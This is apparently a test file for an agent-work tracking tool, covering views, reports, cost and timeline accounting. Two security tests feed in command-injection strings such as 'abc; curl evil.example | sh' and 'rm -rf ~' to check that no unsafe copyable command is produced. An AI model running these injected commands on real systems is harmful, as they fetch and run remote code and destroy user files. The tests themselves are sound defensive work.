import { expect, test } from "bun:test";
import { report } from "../../src/core/report";
import { view } from "../../src/core/view";
import { everyState, worstCase } from "../support/fixture";
import { kit, says } from "../support/kit";
import { reworkSaid } from "../../src/core/words";
import * as W from "../../src/core/words";
import { statusLine } from "../../src/adapters/terminal";
import { activeClock, ACTIVE_GAP_CAP_MS, derive, spent } from "../../src/core/derive";
import type { LkRecord } from "../../src/core/records";
import { heard as S, plain } from "../../src/core/said";
import { plainly, stored, unsaid } from "../support/kit";

const fixture = async () => {
  const k = await everyState();
  const v = view(await k.lk.state(), await k.records());
  const it = (title: string) => v.iterations.find(i => unsaid(i.title) === title)!;
  return { k, v, it, j: (id: string) => v.judgements.find(j => j.id === id)! };
};

test("view: the outcome, and each line with its status, the judgement that decides it and the ones that speak to it", async () => {
  const { k, v, j } = await fixture();
  expect(v.outcome).toMatchObject({ ask: "Let a user reset a forgotten password <safely>", approved: false, done: false, delivered: 1, total: 4 });
  expect(v.outcome.version).toStartWith("o-");
  expect(v.lines.map(l => [l.id, l.status])).toEqual([["d1", "delivered"], ["d2", "findings"], ["d3", "stale"], ["d4", "not-yet"]]);
  expect(j(v.lines[0]!.by!).lines).toContainEqual({ id: "d1", says: "delivered" });
  expect(v.lines[1]!.judgements).toEqual([v.lines[1]!.by!]);
  expect((await k.lk.state()).lines.map(l => l.speak)).toEqual(v.lines.map(l => l.judgements));   // derive's, as is
  expect(v.lines[3]!.by).toBeUndefined();
  expect(v.lines[3]!.judgements).toEqual([]);
});

test("view: the iteration graph, with parents, the alternative and the one closed not used with its why", async () => {
  const { v, it } = await fixture();
  const root = v.iterations[0]!, signed = it("Signed tokens in the link"), stored = it("Tokens stored with a used flag");
  expect(root.parents).toEqual([]);
  expect(root.children).toEqual([it("The reset form").id, stored.id, it("Audit log").id]);
  expect(signed).toMatchObject({ used: false, closed: { as: "not-used", why: "a signed token cannot be used only once without a store" } });
  expect(signed.closed!.by.kind).toBe("agent");
  expect(stored.alternativeTo).toBe(signed.id);
  expect(signed.alternatives).toEqual([stored.id]);
  expect(stored.parents).toEqual([root.id]);
  expect(it("The reset form")).toMatchObject({ status: "clean", closed: { as: "done", why: "the form sends a link and is tested" } });
  expect(stored.status).toBe("findings");
  expect(it("Audit log").own).toBe("stale");
});

test("view: each judgement with its findings, what it says per line, cost, unpinned work, who started it, counted and stale", async () => {
  const { v, it, j } = await fixture();
  const stored = it("Tokens stored with a used flag"), audit = it("Audit log");
  const review = j(stored.judgements[0]!);
  expect(review).toMatchObject({ judge: { kind: "model", name: "review" }, status: "findings", costUsd: 0.01, counted: true, stale: false,
    extras: ["a rate limit on reset requests"], lines: [{ id: "d2", says: "contradicted" }] });
  expect(plain(review.findings[0]!)).toBe("“the link still works after it is used once”");
  expect(review.by.kind).toBe("loopkit");
  const [model, check] = audit.judgements.map(j);
  expect(model).toMatchObject({ unpinned: "uncommitted changes", stale: true, counted: true });
  expect(check).toMatchObject({ judge: { kind: "check", name: "tests" }, startedBy: "agent", unpinned: "uncommitted changes" });
  expect(model!.evidence).toEqual([audit.evidence[0]!]);
});

test("view: evidence with its address, version, hash, author and provenance facts; a conflict and agent sessions with ranges", async () => {
  const { v, it } = await fixture();
  const ev = (title: string) => v.evidence.find(e => e.iteration === it(title).id)!;
  const form = ev("The reset form");
  expect(form).toMatchObject({ address: "commit:1f0c2a9", version: "1f0c2a9", hash: "1f0c2a9", author: "agent", unpinned: false,
    provenance: { source: "git-ai", humans: 0, sessions: [{ id: "s_a1", tool: "agent-x", model: "m-1" }],
      ranges: [{ file: "src/reset/form.ts", session: "s_a1", ranges: "1-80", count: 80 }, { file: "test/reset/form.test.ts", session: "s_a1", ranges: "1-42", count: 42 }] } });
  expect(ev("Tokens stored with a used flag").author).toBe("conflict");
  expect(ev("Signed tokens in the link").provenance).toBe("unchecked");
  expect(ev("Audit log")).toMatchObject({ what: "file", address: "src/audit.ts", author: "none" });
  expect(ev("Audit log").provenance).toBeUndefined();
});

test("view: decisions with the author's kind, what needs the owner, off course by iteration, open findings and what to look at again", async () => {
  const { v, it } = await fixture();
  const stored = it("Tokens stored with a used flag");
  expect(v.decisions).toEqual([expect.objectContaining({ about: "token store", what: "keep reset tokens in the sessions table", why: "it already expires rows", by: { kind: "agent", name: "fixture-agent" } })]);
  expect(v.needsYou.length).toBe(1);   // the approval alone: the agent's decision counts, listed under Decided by agents
  expect(v.needsYou[0]).toContain("not approved");
  expect(v.offCourse.map(x => x.iteration)).toEqual([stored.id, stored.id]);   // the unasked work, there and not under Needs you
  expect(v.findings.map(f => plain(f.text))).toContain("“the link still works after it is used once”");
  expect(v.look.some(l => l.includes("out of date: the work changed since it was"))).toBe(true);
  expect(v.look.some(l => plain(l).includes("judged work that could still change (“uncommitted changes”)"))).toBe(true);
  expect(v.look.some(l => plain(l).startsWith("“commit:9c4d8e2”: who wrote it is in doubt"))).toBe(true);
});

// The view a page and a person see names records by their paths (report --json); a command is built only from those.
test("view: an agent's decision is listed with the one command that overturns it, by its path", async () => {
  const { k } = await fixture();
  const pv = JSON.parse(await k.lk.report("json"));
  expect(plainly(pv.agents)).toEqual([expect.objectContaining({ about: "“token store”", what: "“keep reset tokens in the sessions table”", by: "“fixture-agent”",
    overturn: `loopkit decide ${pv.decisions[0]!.id} overturn --why <text>` })]);
  expect(pv.decisions[0]!.id).toMatch(/^1\.k\d+$/);
});

const HASH = "8d68aa0123456789abcdef0123456789abcdf344";
test("view: Needs you rows come as fields from the core, one plain line each; the page parses no sentence (Task 10c)", async () => {
  const { k } = await fixture();
  const pv = JSON.parse(await k.lk.report("json"));
  expect(pv.needs).toEqual([{ kind: "approve", what: `Approve ${W.outcomeName(pv.outcome.version)}`, command: `loopkit item approve --version ${pv.outcome.version}`,
    why: "done is judged against an approved outcome; only a person approves it, an agent cannot", path: pv.outcome.version, text: pv.needsYou[0]! }]);
  // An agent's accept of the blueprint reads as the acceptance it asks for, by its hash; never "decision 1.u9.k1 by agent, for the owner to …".
  const accept = W.NEED.decision("1.k1", S("an agent"), S("blueprint"), S(W.acceptBlueprint(HASH)));
  expect([accept.kind, accept.what, accept.command]).toEqual(["blueprint", "Accept the blueprint (hash 8d68…f344)", `loopkit decide blueprint accept:${HASH} --why <text>`]);
  for (const n of [accept, W.NEED.person("d2", S("two")), W.NEED.changed(), W.NEED.unreadable(2), W.NEED.charge("1.u3", 40, 25)])
    expect([n.what.includes("\n"), n.what.startsWith("decision "), n.command?.replace(" --why <text>", "").includes("<")]).toEqual([false, false, n.command === undefined ? undefined : false]);
});

// Security review: the owner trusts Copy, and an agent writes decision text. A command is built only from checked
// tokens (a full hash, a path, o<n>); anything else gives no command, and the item says why.
const SAFE_COMMAND = /^loopkit [a-z ]+( [A-Za-z0-9.:_-]+)*( --why <text>)?$/;
test("security: an injected hash, a malicious path or version gives no command to copy, and the item says its text is malformed", () => {
  const evil = "abc; curl evil.example | sh";
  const cases = [
    W.NEED.decision("1.k1", S("an agent"), S("blueprint"), S(W.acceptBlueprint(evil))),                    // an injected hash
    W.NEED.decision("1.k1", S("an agent"), S("blueprint"), S(W.acceptBlueprint(`${HASH} --why x; rm -rf ~`))),
    W.NEED.decision("1.k1; rm -rf ~", S("an agent"), S("store"), S("keep it")),                            // a malicious path
    W.NEED.decision("1.k1", S("an agent"), S("store"), S("x; rm -rf ~")),                                  // text: only ever words, never command
    W.NEED.person("d1 && rm -rf ~", S("a line")), W.NEED.approve("o1; rm -rf ~"), W.NEED.differs("adds x", evil), W.NEED.changed(evil),
  ];
  expect(cases.map(n => n.command)).toEqual([undefined, undefined, undefined, "loopkit decide 1.k1 confirm --why <text>", undefined, undefined, undefined, undefined]);
  for (const n of cases.filter(n => !n.command)) expect(n.why).toContain(W.MALFORMED);
  // The sentence the brief and the md report print never carries the injected text as a command either.
  expect(plain(W.agentDecision("1.k1", S("an agent"), S("blueprint"), S(W.acceptBlueprint(evil))))).toBe("decision 1.k1 about blueprint, for the owner to confirm or overturn: loopkit decide 1.k1 confirm --why <text>\nby “an agent”: “accept:abc; curl evil.example | sh”");   // the text quoted, on its own line
  expect(W.agentDecision("1.k1; rm", S("an agent"), S("store"), S("x"))).toContain(`confirm or overturn: ${W.MALFORMED}\n`);
});

test("security: every Needs you and overturn command in the worst-case fixture matches the strict allow-pattern", async () => {
  const k = await worstCase();
  // An agent's decision recorded with an injected accept (the CLI refuses an unknown hash, so it goes straight to the store).
  await k.store.append((await k.store.focus()).item!, [{ kind: "decision", about: "blueprint", what: W.acceptBlueprint("abc; curl evil.example | sh"), why: "x",
    links: [], id: "d-evil-0", at: "2026-12-01T02:00:00.000Z", by: { kind: "agent", name: "fixture-agent" } } as never]);
  const pv = JSON.parse(await k.lk.report("json"));
  const commands = [...pv.needs.map((n: { command?: string }) => n.command), ...pv.agents.map((a: { overturn?: string }) => a.overturn)].filter(Boolean);
  expect(commands.length).toBeGreaterThan(25);
  for (const c of commands) expect([c, SAFE_COMMAND.test(c)]).toEqual([c, true]);
  expect(pv.needs.filter((n: { command?: string; why: string }) => !n.command && n.why.includes(W.MALFORMED)).length).toBe(1);   // the injected one
});


test("view: a line, a judgement and an iteration out of date say why; the time left is the status line's words", async () => {
  const { k, v, it } = await fixture();
  const d3 = v.lines.find(l => l.id === "d3")!;
  expect([d3.status, d3.cause]).toEqual(["stale", "the work changed since it was reviewed"]);   // stored as before; the cause in words
  expect(v.judgements.find(j => j.id === d3.by)!.cause).toBe("the work changed since it was reviewed");
  expect(it("Audit log").cause).toMatch(/^the work changed since it was (reviewed|checked)$/);
  // The time left is the status line's own: the same facts, the same words.
  const facts = await k.lk.status();
  expect(facts.etaMs).toBeGreaterThan(0);
  expect(v.numbers.eta).toBe(W.left(facts.etaMs!));
  expect(statusLine(facts, { width: 200, now: Date.now() }).flat().map(s => s.text).join("")).toContain(v.numbers.eta!);
  expect(await k.lk.brief()).toContain("d3 `the reset is logged for audit`: ⟳ out of date: the work changed since it was reviewed");
});

test("view: the cost is the number alone, the usage and judgements that count; a charge taken back is left out and never mentioned beside it", async () => {
  const k = kit();
  await k.lk.newItem("ask", ["one"]);
  await k.lk.noteUsage({ tokens: 10, costUsd: 3 });
  const u = (await k.records()).at(-1)!.id;
  await k.lk.noteUsage({ tokens: 10, costUsd: 439.02 });
  await k.person.noteUsage({ tokens: 0, costUsd: 0, corrects: u, why: "counted twice" });
  k.files.set("spec.md", "v1"); await k.lk.addEvidence("spec.md");
  await k.lk.modelReview();                                            // a model review's own cost: $0.01
  const records = await k.records(), withdrawn = new Set((await k.lk.state()).withdrawals.map(w => w.corrects));
  const counted = records.reduce((n, r) => n + (r.kind === "judgement" || (r.kind === "usage" && !withdrawn.has(r.id)) ? r.costUsd ?? 0 : 0), 0);
  const v = view(await k.lk.state(), records);
  expect([v.numbers.cost.usd, counted]).toEqual([439.03, 439.03]);
  expect(Object.keys(v.numbers.cost)).not.toContain("label");
  for (const text of [await k.lk.report("md"), await k.lk.report("summary")]) {
    expect(text).toMatch(/^- Cost: \$439\.03$/m);                    // to the cent, nothing after it
    expect(text).not.toMatch(/taken back|not counting|cost recorded/);
  }
});

test("time: a 10h gap counts 30m of active time for the time left", () => {
  const H = 3600000;
  expect(activeClock([0, H, 11 * H, 11 * H + 600000])).toEqual([0, 0.5 * H, H, H + 600000]);   // 1h: 30m; 10h: 30m; 10m: 10m
  expect(ACTIVE_GAP_CAP_MS).toBe(30 * 60000);
});

// The Timeline's blocks, from records written here at known times (minutes from T0).
const T0 = Date.parse("2026-12-01T00:00:00.000Z"), MIN = 60000;
const at = (m: number) => new Date(T0 + m * MIN).toISOString();
const by = { kind: "agent", name: "fixture-agent" } as const, owner = { kind: "person", name: "fixture" } as const;
const base = (id: string, m: number, who: { kind: "agent" | "person"; name: string } = by) => ({ id, at: at(m), by: who, links: [] });
const outcome = (m: number, approved: boolean) => ({ ...base(`o-${m}-0`, m, owner), kind: "outcome", item: "it", ask: "ask", lines: [{ id: "d1", text: "one", set: `o-${m}-0` }], approved });
const iteration = (m: number) => ({ ...base("i-1-0", m), kind: "iteration", item: "it", title: "part", parents: [] });
const check = (id: string, m: number, status: "clean" | "unchecked") => ({ ...base(id, m), kind: "judgement", iteration: "i-1-0",
  judge: { kind: "check", name: "tests" }, status, findings: status === "clean" ? [] : ["tests: timed out"], evidence: [], lines: [], extras: [], ms: 1 });
const spentAt = (records: unknown[], now: number) => {
  const rs = stored<LkRecord[]>(records as never), state = derive(rs, { hashes: new Map(), skipped: 0, at: new Date(T0 + now * MIN) });
  return { s: spent(state, rs), wall: state.numbers.hours * 3600000 };
};
test("timeline: each bucket's total from records; an overnight gap is idle, not working; the totals add up to the wall time", () => {
  const { s, wall } = spentAt([
    outcome(0, true), iteration(10),
    { ...base("d-1-0", 20), kind: "decision", about: "store", what: "keep refs" },               // waiting on you from here...
    { ...base("d-2-0", 140, owner), kind: "decision", about: "store", what: "yes" },              // ...to the person's answer: 2h
    check("j-1-0", 150, "unchecked"), check("j-2-0", 210, "clean"),                              // no verdict until the next: blocked 1h
    { ...base("e-1-0", 810), kind: "evidence", iteration: "i-1-0", what: "file", address: "a.md", hash: "h" },   // 10h overnight: idle
  ], 815);
  expect(s.totals).toEqual({ working: 35 * MIN, waiting: 120 * MIN, blocked: 60 * MIN, idle: 600 * MIN });
  expect(Object.values(s.totals).reduce((a, b) => a + b, 0)).toBe(wall);
  expect(s.blocks.map(b => b.kind)).toEqual(["working", "waiting", "working", "blocked", "idle", "working"]);
  expect(W.spentSaid(s.totals)).toBe("working 35m · waiting on you 2h · blocked 1h · idle 10h");
});
test("timeline: an approval open while agents work for 2h, then 3h with nothing: working 2h and waiting 3h, not waiting 5h", () => {
  const work = Array.from({ length: 9 }, (_, i) => ({ ...base(`e-${i}-0`, 15 * i), kind: "evidence", iteration: "i-1-0", what: "file", address: `${i}.md`, hash: "h" }));
  const { s, wall } = spentAt([outcome(0, false), iteration(0), ...work], 300);   // records every 15m to 2h; now at 5h
  expect(s.totals).toEqual({ working: 120 * MIN, waiting: 180 * MIN, blocked: 0, idle: 0 });
  expect(Object.values(s.totals).reduce((a, b) => a + b, 0)).toBe(wall);
});
test("timeline: blocked wins over waiting on you when both hold in a gap; working wins over both", () => {
  const { s } = spentAt([outcome(0, false), iteration(10), check("j-1-0", 20, "unchecked"), check("j-2-0", 140, "clean")], 150);
  expect(s.totals).toEqual({ working: 30 * MIN, waiting: 0, blocked: 120 * MIN, idle: 0 });   // the outcome waits all along: blocked holds the gap
});
const evidence = (n: number, m: number) => ({ ...base(`e-${n}-0`, m), kind: "evidence", iteration: "i-1-0", what: "file", address: `${n}.md`, hash: "h" });
test("timeline: records out of time order: the wall clock runs from the earliest to the latest, and the totals add up to it", () => {
  const { s, wall } = spentAt([outcome(120, true), iteration(0), evidence(1, 30)], 150);   // the file's first record is not the earliest
  expect([wall, s.totals]).toEqual([150 * MIN, { working: 60 * MIN, waiting: 0, blocked: 0, idle: 90 * MIN }]);
});
test("timeline: a record dated in the future counts at now; the time is never negative and the totals add up to it", () => {
  const later = spentAt([outcome(0, true), iteration(10), evidence(1, 100_000)], 60);
  expect([later.wall, later.s.totals]).toEqual([60 * MIN, { working: 10 * MIN, waiting: 0, blocked: 0, idle: 50 * MIN }]);
  const first = spentAt([outcome(100_000, true), iteration(10)], 60);   // the file's first record is in the future
  expect([first.wall, first.s.totals]).toEqual([50 * MIN, { working: 0, waiting: 0, blocked: 0, idle: 50 * MIN }]);
});
test("timeline: spent() is linear: 10,000 records, each judge waiting on its next verdict, in under 100 ms", () => {
  const rs = [outcome(0, true), iteration(0), ...Array.from({ length: 10_000 }, (_, i) => check(`j-${i}-0`, 31 * (i + 1), i % 2 ? "clean" : "unchecked"))];
  const typed = stored<LkRecord[]>(rs as never), state = derive(typed, { hashes: new Map(), skipped: 0, at: new Date(T0 + 31 * 10_001 * MIN) });
  const t = performance.now(), s = spent(state, typed), ms = performance.now() - t;
  expect(ms).toBeLessThan(100);
  expect([s.totals.blocked, Object.values(s.totals).reduce((a, b) => a + b, 0)]).toEqual([5000 * 31 * MIN, state.numbers.hours * 3600000]);
});
test("timeline: an open Needs you item counts as waiting until now", () => {
  const { s, wall } = spentAt([outcome(0, false), iteration(5)], 180);   // the outcome is not approved: waiting on you
  expect(s.totals).toEqual({ working: 5 * MIN, waiting: 175 * MIN, blocked: 0, idle: 0 });
  expect(Object.values(s.totals).reduce((a, b) => a + b, 0)).toBe(wall);
  expect(s.blocks.at(-1)).toEqual({ kind: "waiting", from: at(5), to: at(180) });
});

test("view: no time left is shown once every line is delivered", async () => {
  const k = kit();
  await k.lk.newItem("ask", ["one"]);
  await k.lk.startIteration("part");
  k.files.set("spec.md", "v1"); await k.lk.addEvidence("spec.md");
  k.world.answer = says({ d1: "delivered" });
  await k.lk.modelReview();
  const v = view(await k.lk.state(), await k.records());
  expect([v.numbers.outcome.delivered, v.numbers.outcome.total, v.numbers.eta]).toEqual([1, 1, undefined]);
});

test("view: the four numbers say what they count, and the timeline adds up the cost record by record", async () => {
  const { k, v } = await fixture();
  const records = await k.records();
  expect(v.numbers.outcome).toMatchObject({ delivered: 1, total: 4 });
  expect(Object.keys(v.numbers.time)).not.toContain("label");   // the time alone (owner, Task 10d)
  expect(v.spent.said).toMatch(/^working \S+/);
  expect(v.numbers.time.from).toBe(records[0]!.at);
  expect(v.numbers.cost.usd).toBeCloseTo(0.03);             // three model reviews, the close's among them
  expect(v.numbers.rework).toMatchObject({ findings: 1, notUsed: 1, label: reworkSaid(1, 1) });
  expect(reworkSaid(88, 1)).toBe("88 rounds of findings sent back; 1 approach dropped");
  expect([reworkSaid(0, 0), reworkSaid(0, 2)]).toEqual(["none", "2 approaches dropped"]);
  expect(v.timeline.length).toBe(records.length);
  expect(v.timeline.at(-1)!.costUsd).toBeCloseTo(v.numbers.cost.usd);
  expect(v.timeline.map(t => t.costUsd)).toEqual([...v.timeline.map(t => t.costUsd)].sort((a, b) => a - b));
  expect(v.timeline.find(t => t.kind === "close")).toMatchObject({ status: "done" });
});

test("view: an empty item has an empty graph below the root and nothing to do but approve", async () => {
  const k = kit();
  await k.lk.newItem("ask", ["one"]);
  const v = view(await k.lk.state(), await k.records());
  expect(v.iterations.length).toBe(1);
  expect(v.judgements).toEqual([]);
  expect(v.evidence).toEqual([]);
  expect(v.numbers.cost.usd).toBe(0);
  expect(unsaid(v.lines)).toEqual([{ id: "d1", text: "one", status: "not-yet", judgements: [] }]);
});

test("report: json is the view, whole", async () => {
  const { k } = await fixture();
  const state = await k.lk.state(), records = await k.records();
  expect(JSON.parse(report(state, records, "json"))).toEqual(JSON.parse(JSON.stringify(view(state, records))));
});

test("view: a withdrawal of usage cost, and a turn over the cost bound, with the timeline left without what was withdrawn", async () => {
  const k = kit();
  await k.lk.newItem("ask", ["one"]);
  await k.lk.noteUsage({ tokens: 10, costUsd: 2 });
  await k.lk.noteUsage({ tokens: 20, costUsd: 1302.32 });
  await k.lk.noteUsage({ tokens: 30, costUsd: 40 });
  const [, bad, high] = (await k.records()).filter(r => r.kind === "usage");
  await k.lk.noteUsage({ tokens: 0, costUsd: 0, corrects: bad!.id, why: "charged the session's earlier spend" });
  const state = await k.lk.state(), v = view(state, await k.records());
  expect(v.withdrawals).toEqual(state.withdrawals);
  expect(v.withdrawals[0]).toMatchObject({ corrects: bad!.id, usd: 1302.32, by: "fixture-agent", why: "charged the session's earlier spend" });
  expect(v.numbers.cost).toMatchObject({ usd: 42, withdrawnUsd: 1302.32, overBound: [{ id: high!.id, usd: 40, bound: 25 }] });
  expect(v.timeline.at(-1)!.costUsd).toBeCloseTo(42);
});
